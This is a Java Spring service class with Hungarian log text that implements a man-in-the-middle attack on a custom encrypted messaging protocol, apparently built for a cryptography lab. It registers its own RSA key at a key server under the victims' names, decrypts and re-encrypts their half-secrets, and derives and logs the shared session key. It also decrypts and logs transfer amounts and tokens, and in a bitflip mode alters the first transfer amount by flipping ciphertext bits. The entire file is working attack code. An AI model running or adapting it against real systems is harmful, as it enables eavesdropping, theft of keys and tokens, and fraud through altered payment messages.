package org.example.service;

import lombok.Getter;
import lombok.RequiredArgsConstructor;
import lombok.extern.slf4j.Slf4j;
import org.example.CipherEngine;
import org.example.ReadConfig;
import org.example.dto.MessageIn;
import org.example.model.Algorithm;
import org.example.model.Partner;
import org.example.model.ProxyModell;
import org.example.model.Victims;
import org.springframework.beans.factory.annotation.Value;
import org.springframework.http.MediaType;
import org.springframework.scheduling.annotation.Async;
import org.springframework.stereotype.Service;
import org.springframework.web.client.RestClient;
import tools.jackson.core.type.TypeReference;
import tools.jackson.databind.ObjectMapper;

import javax.crypto.Cipher;
import javax.crypto.spec.OAEPParameterSpec;
import javax.crypto.spec.PSource;
import java.math.BigInteger;
import java.nio.charset.StandardCharsets;
import java.security.*;
import java.security.interfaces.RSAPrivateKey;
import java.security.interfaces.RSAPublicKey;
import java.security.spec.MGF1ParameterSpec;
import java.security.spec.RSAKeyGenParameterSpec;
import java.security.spec.RSAPublicKeySpec;
import java.time.LocalDateTime;
import java.util.Arrays;
import java.util.Base64;
import java.util.HexFormat;
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;

@Service
@Slf4j
@RequiredArgsConstructor
public class ProxyService {
    private final StringBuffer logok = new StringBuffer();
    private final ObjectMapper objectMapper = new ObjectMapper();
    private final RestClient  restClient;
    private final Victims victims = new Victims();
    private final Map<String, Victims> sessions = new ConcurrentHashMap<>();
    @Value("${public.url}")
    private String publicUrl;
    @Getter
    private volatile KeyPair rsaKeyPair;

    public void attack(ProxyModell modell) throws Exception {


        if (modell.getMode().equals("passive")){
            victims.setMsgSent(0);
            victims.setBitflip(false);
            victims.setName1(modell.getVictims().getFirst());
            victims.setName2(modell.getVictims().getLast());

            Partner partner1 = restClient.get()
                    .uri(modell.getKeyServer() + "/lookup/{id}", victims.getName1())
                    .retrieve()
                    .body(Partner.class);

            victims.setUrl1(partner1.getUrl());
            victims.setPubkey1(partner1.getPubkey());

            Partner partner2 = restClient.get()
                    .uri(modell.getKeyServer() + "/lookup/{id}", victims.getName2())
                    .retrieve()
                    .body(Partner.class);

            victims.setUrl2(partner2.getUrl());
            victims.setPubkey2(partner2.getPubkey());

            modifyAfterConfigure(modell.getKeyServer(), victims.getName1(), victims.getName2());
        }

        if (modell.getMode().equals("bitflip")){
            victims.setOriginal_amount(modell.getOriginal_amount());
            victims.setTarget_amount(modell.getTarget_amount());
            victims.setMsgSent(0);
            victims.setBitflip(true);
            victims.setName1(modell.getVictims().getFirst());
            victims.setName2(modell.getVictims().getLast());

            Partner partner1 = restClient.get()
                    .uri(modell.getKeyServer() + "/lookup/{id}", victims.getName1())
                    .retrieve()
                    .body(Partner.class);

            victims.setUrl1(partner1.getUrl());
            victims.setPubkey1(partner1.getPubkey());

            Partner partner2 = restClient.get()
                    .uri(modell.getKeyServer() + "/lookup/{id}", victims.getName2())
                    .retrieve()
                    .body(Partner.class);

            victims.setUrl2(partner2.getUrl());
            victims.setPubkey2(partner2.getPubkey());

            regist(victims.getName1(), modell.getKeyServer(), victims.getPubkey1().get("n"), victims.getPubkey1().get("e"));
            regist(victims.getName2(), modell.getKeyServer(), victims.getPubkey2().get("n"), victims.getPubkey2().get("e"));
        }
    }

    @Async
    public void processEnvelope(MessageIn messageIn) throws Exception {
        String sessionId = messageIn.getSession_id();
        Victims currentVictims = sessions.computeIfAbsent(sessionId, id -> createSessionVictims());
        appendLog(messageIn.getSession_id(), "fogadas, " + messageIn);
        if (messageIn.getType().equals("hello"))
        {
            currentVictims.setInitiator(messageIn.getFrom());
            send(messageIn, messageIn.getTo());
            appendLog(messageIn.getSession_id(), "tovabbitva neki: "+messageIn.getTo());
        } else if (messageIn.getType().equals("ack")){
            Map<String, Object> payload = decodeJson(messageIn.getPayload());
            currentVictims.setChosen(objectMapper.convertValue(payload.get("chosen"), Algorithm.class));
            send(messageIn, messageIn.getTo());
            appendLog(messageIn.getSession_id(), "chosen algoritmus kinyerve, tovabbitva neki: "+messageIn.getTo());

            Algorithm aes128 = new Algorithm("AES-128", 16, "CBC", "SF");
            if (currentVictims.getBitflip() && !currentVictims.getChosen().equals(aes128)){
                appendLog(messageIn.getSession_id(), "hiba, a chosen algoritmus nem aes-128, cbc, sf "+messageIn.getTo());
            }
        } else if (messageIn.getType().equals("halfsecret")){

            if (currentVictims.getBitflip()){
                send(messageIn, messageIn.getTo());
                appendLog(messageIn.getSession_id(), "tovabbitva neki: "+messageIn.getTo());
            }

            else if (messageIn.getFrom().equals(currentVictims.getInitiator())){
                if (currentVictims.getInitiator().equals(currentVictims.getName1())){
                    byte[] partnerSecret = decryptRsaOaep(rsaKeyPair.getPrivate(), messageIn.getPayload());
                    currentVictims.setHalfsecret1(partnerSecret);
                    appendLog(messageIn.getSession_id(), " Kezdemenyzeyo partner feltitok visszafejtve: " + HexFormat.of().formatHex(partnerSecret));
                    String encryptedSecret = encryptRsaOaep(buildRsaPublicKey(currentVictims.getPubkey2()), partnerSecret);
                    MessageIn hsEnvelope = new MessageIn("halfsecret", messageIn.getFrom(), messageIn.getTo(), messageIn.getSession_id(), encryptedSecret);
                    appendLog(messageIn.getSession_id(), "kuldes, " + hsEnvelope);
                    send(hsEnvelope, messageIn.getTo());
                } else {
                    byte[] partnerSecret = decryptRsaOaep(rsaKeyPair.getPrivate(), messageIn.getPayload());
                    currentVictims.setHalfsecret2(partnerSecret);
                    appendLog(messageIn.getSession_id(), " Kezdemenyezo partner feltitok visszafejtve: " + HexFormat.of().formatHex(partnerSecret));
                    String encryptedSecret = encryptRsaOaep(buildRsaPublicKey(currentVictims.getPubkey1()), partnerSecret);
                    MessageIn hsEnvelope = new MessageIn("halfsecret", messageIn.getFrom(), messageIn.getTo(), messageIn.getSession_id(), encryptedSecret);
                    appendLog(messageIn.getSession_id(), "kuldes, " + hsEnvelope);
                    send(hsEnvelope, messageIn.getTo());
                }
            }else{
                if (messageIn.getFrom().equals(currentVictims.getName1())){
                    byte[] partnerSecret = decryptRsaOaep(rsaKeyPair.getPrivate(), messageIn.getPayload());
                    currentVictims.setHalfsecret1(partnerSecret);
                    appendLog(messageIn.getSession_id(), " Valaszolo partner feltitok visszafejtve: " + HexFormat.of().formatHex(partnerSecret));
                    String encryptedSecret = encryptRsaOaep(buildRsaPublicKey(currentVictims.getPubkey2()), partnerSecret);
                    MessageIn hsEnvelope = new MessageIn("halfsecret", messageIn.getFrom(), messageIn.getTo(), messageIn.getSession_id(), encryptedSecret);
                    appendLog(messageIn.getSession_id(), "kuldes, " + hsEnvelope);
                    send(hsEnvelope, messageIn.getTo());
                } else {
                    byte[] partnerSecret = decryptRsaOaep(rsaKeyPair.getPrivate(), messageIn.getPayload());
                    currentVictims.setHalfsecret2(partnerSecret);
                    appendLog(messageIn.getSession_id(), " Valaszolo partner feltitok visszafejtve: " + HexFormat.of().formatHex(partnerSecret));
                    String encryptedSecret = encryptRsaOaep(buildRsaPublicKey(currentVictims.getPubkey1()), partnerSecret);
                    MessageIn hsEnvelope = new MessageIn("halfsecret", messageIn.getFrom(), messageIn.getTo(), messageIn.getSession_id(), encryptedSecret);
                    appendLog(messageIn.getSession_id(), "kuldes, " + hsEnvelope);
                    send(hsEnvelope, messageIn.getTo());
                }

                deriveSharedKey(currentVictims,sessionId);
            }

        } else if (messageIn.getType().equals("msg")) {

            if (currentVictims.getBitflip()){
                // csak az elsoben van utalas
                 if (currentVictims.getInitiator().equals(messageIn.getFrom()) && currentVictims.getMsgSent().equals(0)){
                     byte[] payloadBytes = Base64.getDecoder().decode(messageIn.getPayload());
                     byte[] origBytes = currentVictims.getOriginal_amount().getBytes(StandardCharsets.UTF_8);
                     byte[] targetBytes = currentVictims.getTarget_amount().getBytes(StandardCharsets.UTF_8);

                     for ( int i = 0; i < 9; i++){
                         byte mask = (byte) (origBytes[i] ^ targetBytes[i]);
                         payloadBytes[i + 7] = (byte) (payloadBytes[i + 7] ^ mask);
                     }
                     appendLog(messageIn.getSession_id(), "modositottuk az utalast");
                     String modifiedPayload = Base64.getEncoder().encodeToString(payloadBytes);
                     messageIn.setPayload(modifiedPayload);
                     currentVictims.setMsgSent(1);
                 }

                appendLog(messageIn.getSession_id(), "kuldes, " + messageIn);
                send(messageIn, messageIn.getTo());
            } else {
                String plaintext = decryptMsg(currentVictims, sessionId, messageIn.getPayload());
                checkAndLogTransfer(sessionId, plaintext);
                appendLog(messageIn.getSession_id(), "kuldes, " + messageIn);
                send(messageIn, messageIn.getTo());
            }
        } else if (messageIn.getType().equals("bye")) {
            sessions.remove(sessionId);
            appendLog(messageIn.getSession_id(), "kuldes, " + messageIn);
            send(messageIn, messageIn.getTo());
        }
    }

    public void deriveSharedKey(Victims currentVictims, String sessionId) throws Exception {
        byte[] keyB, keyA;
        if (currentVictims.getInitiator().equals(currentVictims.getName1())) {
            keyA = currentVictims.getHalfsecret1();
            keyB = currentVictims.getHalfsecret2();
        } else {
            keyA = currentVictims.getHalfsecret2();
            keyB = currentVictims.getHalfsecret1();
        }
        int keyLength = getKeyLengthBytes(currentVictims.getChosen().getCipher());

        MessageDigest sha256 = MessageDigest.getInstance("SHA-256");
        sha256.update(keyA);
        sha256.update(keyB);
        byte[] fullHash = sha256.digest();
        byte[] derivedKey = Arrays.copyOf(fullHash, keyLength);
        currentVictims.setSharedKeyBytes(derivedKey);

        appendLog(sessionId, "kozos szimmetrikus kulcs: " + HexFormat.of().formatHex(derivedKey));
    }

    private void send(MessageIn messageIn, String clienId){
        String url;
        if (clienId.equals(victims.getName1())){
            url = victims.getUrl1();
        }
        else{
            url = victims.getUrl2();
        }
        restClient.post()
                .uri(url + "/inbox")
                .contentType(MediaType.APPLICATION_JSON)
                .body(messageIn)
                .retrieve()
                .toBodilessEntity();
    }

    private void appendLog(String sessionId, String event) {
        String line = LocalDateTime.now() + ", proxy "  + ", session_id: " +sessionId + ",event: "  + event;
        log.info(line);
        logok.append(line).append("\n");
    }

    public synchronized void modifyAfterConfigure(String currentKeyServerUrl, String clientId, String clientId2) throws Exception {

        KeyPairGenerator kpg = KeyPairGenerator.getInstance("RSA");
        kpg.initialize(new RSAKeyGenParameterSpec(2048, RSAKeyGenParameterSpec.F4));
        this.rsaKeyPair = kpg.generateKeyPair();

        RSAPublicKey publicKey = (RSAPublicKey) this.rsaKeyPair.getPublic();
        RSAPrivateKey privateKey = (RSAPrivateKey) this.rsaKeyPair.getPrivate();

        byte[] nBytes = toUnsignedBytes(publicKey.getModulus());
        byte[] eBytes = toUnsignedBytes(publicKey.getPublicExponent());
        byte[] dBytes = toUnsignedBytes(privateKey.getPrivateExponent());

        appendLog("-","RSA-2048 kulcspar generalva -> n=" + HexFormat.of().formatHex(nBytes)
                + ", e=" + HexFormat.of().formatHex(eBytes)
                + ", d=" + HexFormat.of().formatHex(dBytes));

        String nBase64 = Base64.getEncoder().encodeToString(nBytes);
        String eBase64 = Base64.getEncoder().encodeToString(eBytes); // "AQAB"

        regist(clientId, currentKeyServerUrl, nBase64,eBase64);
        regist(clientId2, currentKeyServerUrl,nBase64,eBase64);

    }

    public void regist(String clientId, String currentKeyServerUrl, String nBase64, String eBase64){
        Partner regist = new Partner(clientId, publicUrl, Map.of( "n", nBase64, "e", eBase64));

        appendLog("-","regisztracio kuldese (POST " + currentKeyServerUrl + "/register), url: " + publicUrl);

        restClient.post()
                .uri(currentKeyServerUrl + "/register")
                .contentType(MediaType.APPLICATION_JSON)
                .body(regist)
                .retrieve()
                .toBodilessEntity();

        appendLog("-","regisztracio sikeres (" + currentKeyServerUrl + "/register)");
    }

    private byte[] toUnsignedBytes(BigInteger value) {
        byte[] bytes = value.toByteArray();
        if (bytes.length > 1 && bytes[0] == 0) {
            return Arrays.copyOfRange(bytes, 1, bytes.length);
        }
        return bytes;
    }

    private Map<String, Object> decodeJson(String base64Payload) throws Exception {
        byte[] decodedBytes = Base64.getDecoder().decode(base64Payload);
        String json = new String(decodedBytes, StandardCharsets.UTF_8);
        return objectMapper.readValue(json, new TypeReference<>() {});
    }

    public String encryptRsaOaep(PublicKey publicKey, byte[] data) throws Exception {
        Cipher cipher = Cipher.getInstance("RSA/ECB/OAEPPadding");
        OAEPParameterSpec oaepParams = new OAEPParameterSpec(
                "SHA-256",
                "MGF1",
                MGF1ParameterSpec.SHA256,
                PSource.PSpecified.DEFAULT
        );
        cipher.init(Cipher.ENCRYPT_MODE, publicKey, oaepParams);
        byte[] encrypted = cipher.doFinal(data);
        return Base64.getEncoder().encodeToString(encrypted);
    }

    public byte[] decryptRsaOaep(PrivateKey privateKey, String base64Ciphertext) throws Exception {
        byte[] cipherBytes = Base64.getDecoder().decode(base64Ciphertext);
        Cipher cipher = Cipher.getInstance("RSA/ECB/OAEPPadding");
        OAEPParameterSpec oaepParams = new OAEPParameterSpec(
                "SHA-256",
                "MGF1",
                MGF1ParameterSpec.SHA256,
                PSource.PSpecified.DEFAULT
        );
        cipher.init(Cipher.DECRYPT_MODE, privateKey, oaepParams);
        return cipher.doFinal(cipherBytes);
    }

    private PublicKey buildRsaPublicKey(Map<String, String> pubkey) throws Exception {
        byte[] nBytes = Base64.getDecoder().decode(pubkey.get("n"));
        byte[] eBytes = Base64.getDecoder().decode(pubkey.get("e"));

        BigInteger modulus = new BigInteger(1, nBytes);
        BigInteger exponent = new BigInteger(1, eBytes);

        RSAPublicKeySpec spec = new RSAPublicKeySpec(modulus, exponent);
        KeyFactory factory = KeyFactory.getInstance("RSA");
        return factory.generatePublic(spec);
    }

    public String getLog(){
        return logok.toString();
    }

    private Victims createSessionVictims() {
        Victims sessionVictims = new Victims();
        sessionVictims.setName1(victims.getName1());
        sessionVictims.setName2(victims.getName2());
        sessionVictims.setUrl1(victims.getUrl1());
        sessionVictims.setUrl2(victims.getUrl2());
        sessionVictims.setPubkey1(victims.getPubkey1());
        sessionVictims.setPubkey2(victims.getPubkey2());
        sessionVictims.setBitflip(victims.getBitflip());
        sessionVictims.setMsgSent(0);
        sessionVictims.setOriginal_amount(victims.getOriginal_amount());
        sessionVictims.setTarget_amount(victims.getTarget_amount());
        return sessionVictims;
    }

    private int getKeyLengthBytes(String cipher) {
        return switch (cipher.toUpperCase()) {
            case "AES-128" -> 16;
            case "AES-192" -> 24;
            case "AES-256" -> 32;
            case "DES" -> 8;
            case "3DES" -> 24;
            case "VIGENERE-BIN", "CUSTOM" -> 16;
            default -> throw new IllegalArgumentException("Ismeretlen titkosító algoritmus: " + cipher);
        };
    }

    private String decryptMsg(Victims currentVictims, String sessionId, String base64Payload) throws Exception {
        Algorithm algo = currentVictims.getChosen();
        byte[] combined = Base64.getDecoder().decode(base64Payload);

        int ivLen = "ECB".equalsIgnoreCase(algo.getMode()) ? 0 : algo.getBlocksize();
        byte[] iv = Arrays.copyOfRange(combined, 0, ivLen);
        byte[] ciphertext = Arrays.copyOfRange(combined, ivLen, combined.length);

        ReadConfig.Config config = new ReadConfig.Config();
        config.setCipher(algo.getCipher());
        config.setBlocksize(algo.getBlocksize());
        config.setMode(algo.getMode());
        config.setPadding(algo.getPadding());
        config.setKeyBase64(Base64.getEncoder().encodeToString(currentVictims.getSharedKeyBytes()));
        config.setIvBase64(Base64.getEncoder().encodeToString(iv));

        CipherEngine engine = new CipherEngine(config);
        byte[] plaintextBytes = engine.decrypt(ciphertext);
        String plaintext = new String(plaintextBytes, StandardCharsets.UTF_8);

        appendLog(sessionId, "visszafejtes elotti szoveg (base64): " + base64Payload + " | visszafejtes utani szoveg: [" + plaintext + "]");
        return plaintext;
    }

    public void checkAndLogTransfer(String sessionId, String plaintext) {
        if (plaintext != null && plaintext.startsWith("OSSZEG=")) {
            String osszeg = null;
            String token = null;
            String megjegyzes = null;
            for (String part : plaintext.split(";")) {
                if (part.startsWith("OSSZEG=")) {
                    osszeg = part.substring("OSSZEG=".length()).trim();
                } else if (part.startsWith("TOKEN=")) {
                    token = part.substring("TOKEN=".length()).trim();
                } else if (part.startsWith("MEGJEGYZES=")) {
                    megjegyzes = part.substring("MEGJEGYZES=".length()).trim();
                }
            }
            if (osszeg != null && token != null) {
                appendLog(sessionId, "UTALAS osszeg=" + osszeg + " token=" + token + " megjegyzes=" + megjegyzes);
                return;
            }
        }
        appendLog(sessionId, "dekodolt uzenet: " + plaintext);
    }
}
